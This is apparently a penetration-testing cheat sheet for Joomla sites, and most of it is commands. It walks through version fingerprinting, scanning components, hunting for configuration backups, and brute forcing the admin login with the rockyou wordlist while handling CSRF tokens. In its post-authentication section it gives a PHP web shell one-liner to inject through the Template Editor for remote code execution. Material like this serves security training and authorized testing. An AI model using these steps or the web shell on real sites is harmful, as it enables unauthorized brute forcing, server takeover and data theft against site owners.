

***

# 🏢 Joomla CMS Discovery & Enumeration Cheat Sheet

---

> [!danger] 🚫 The "Generic Error" Trap (No User Enum)
> **The Golden Rule of Joomla:** Unlike WordPress, Joomla's login page (`/administrator/index.php`) uses a **generic error message**: *"Username and password do not match or you do not have an account yet."*
> 
> It returns this exact same error for a **wrong password** AND a **fake username**. 
> **Result:** You **cannot** enumerate usernames via the login portal. You are forced to target the default `admin` account or hunt for usernames via other means (like database leaks or author pages).

---

> [!success] 🔍 Manual Footprinting & Version Fingerprinting
> Developers frequently forget to delete default installation files. These are your best friends for exact version fingerprinting.
> 
> **1. The XML Manifest (Most Accurate)**
> ```bash
> curl -s http://target.local/administrator/manifests/files/joomla.xml | xmllint --format -
> # Look for the <version> tag in the XML output.
> ```
> 
> **2. The Readme File (Fastest)**
> ```bash
> curl -s http://target.local/README.txt | head -n 5
> ```
> 
> **3. The Cache XML File (Approximate)**
> ```bash
> curl -s http://target.local/plugins/system/cache/cache.xml | grep version
> ```
> 
> **4. The Page Source & Robots**
> ```bash
> curl -s http://target.local/ | grep "Joomla"
> curl -s http://target.local/robots.txt | grep "administrator"
> ```

---

> [!tip] 🤖 Automated Enumeration Tools
> Do not hunt for components manually; there are thousands of them. Use these dedicated scanners.
> 
> **Droopescan (Best for Versions & Interesting URLs)**
> ```bash
> sudo pip3 install droopescan
> droopescan scan joomla --url http://target.local/
> ```
> 
> **JoomlaScan (Best for Explorable Directories & Components)**
> *Requires Python 2.7. Brute-forces component paths and looks for directory listing.*
> ```bash
> python2 -m pip install bs4
> python2 joomlascan.py -u http://target.local
> ```
> *💡 Pro-Tip: If JoomlaScan finds an "Explorable Directory", browse to it manually! Look for `.sql` backups or exposed configuration files.*

---

> [!warning] 📂 Directory Listing & Backup Hunting
> Joomla's architecture relies heavily on `/components/`, `/modules/`, and `/plugins/`. If directory listing is enabled, these are goldmines.
> 
> ```bash
> # Test for directory listing on key folders
> directories=(
>     "/administrator/components/"
>     "/components/"
>     "/modules/"
>     "/plugins/"
>     "/templates/"
> )
> 
> for dir in "${directories[@]}"; do
>     curl -s "http://target.local$dir" | grep -q "Index of" && echo "Vulnerable: $dir"
> done
> ```
> 
> **Hunt for Configuration Backups:**
> ```bash
> curl -I http://target.local/configuration.php.bak
> curl -I http://target.local/configuration.php.old
> curl -I http://target.local/configuration.php~
> ```

---

> [!info] 🔐 Authentication & Brute Forcing
> Because Joomla uses **CSRF tokens** and strict session management on its login page, raw `curl` bash loops will **fail 100% of the time** (the server will reject the request with "Session Expired"). Use tools that handle tokens automatically.
> 
> **Method 1: joomla-brute.py (Recommended)**
> ```bash
> sudo python3 joomla-brute.py -u http://target.local \
>   -w /usr/share/wordlists/rockyou.txt -usr admin
> ```
> 
> **Method 2: Burp Suite Intruder (The Pro Way)**
> 1. Capture the login POST request in Burp.
> 2. Send to Intruder.
> 3. Set Payload position on the `passwd` parameter.
> 4. Under "Options" -> "Grep - Extract", add a rule to fetch the hidden CSRF token from the response to bypass the protection.

---

> [!danger] ☠️ Post-Authentication (The "Inside Job")
> If you successfully brute-force the `admin` credentials, you can achieve RCE without needing a CVE by abusing the built-in Template Editor.
> 
> **The Template Editor Method:**
> 1. Log into `/administrator/`.
> 2. Navigate to **System > Site Templates**.
> 3. Select an **inactive** template (to avoid breaking the live site).
> 4. Edit the `error.php` or `index.php` file.
> 5. Inject a PHP web shell: `<?php system($_GET['cmd']); ?>`
> 6. Trigger it by visiting the template's URL with `?cmd=id`.

---

> [!info] 📊 Global Joomla Statistics API (Bonus Intel)
> Joomla collects anonymous usage statistics. You can query their public API to see which versions and components are most common in the wild, helping you prioritize which CVEs to look for.
> 
> ```bash
> # Query global CMS version distribution
> curl -s https://developer.joomla.org/stats/cms_version | python3 -m json.tool
> 
> # Query PHP versions and DB types used by Joomla sites
> curl -s https://developer.joomla.org/stats/php_version | jq .
> curl -s https://developer.joomla.org/stats/db_type | jq .
> ```

---

# 🧠 Mental Model

> [!quote] 🎯 Think Like This
> 
> ```text
> Identify CMS ➔ Grab Exact Version (XML/Readme) ➔ Hunt Components ➔ Brute Force 'admin'
> ```
> 
> **Typical Workflow:**
> 
> ```bash
> # 1. Confirm Joomla & grab version
> curl -s http://target.local/administrator/manifests/files/joomla.xml | grep version
> 
> # 2. Scan for vulnerable components and explorable directories
> droopescan scan joomla -u http://target.local
> python2 joomlascan.py -u http://target.local
> 
> # 3. Search Exploit-DB for discovered components (e.g., com_joomgallery)
> searchsploit joomla com_joomgallery
> 
> # 4. If no exploits, brute force the admin portal (handling CSRF tokens)
> python3 joomla-brute.py -u http://target.local -w rockyou.txt -usr admin
> ```

***

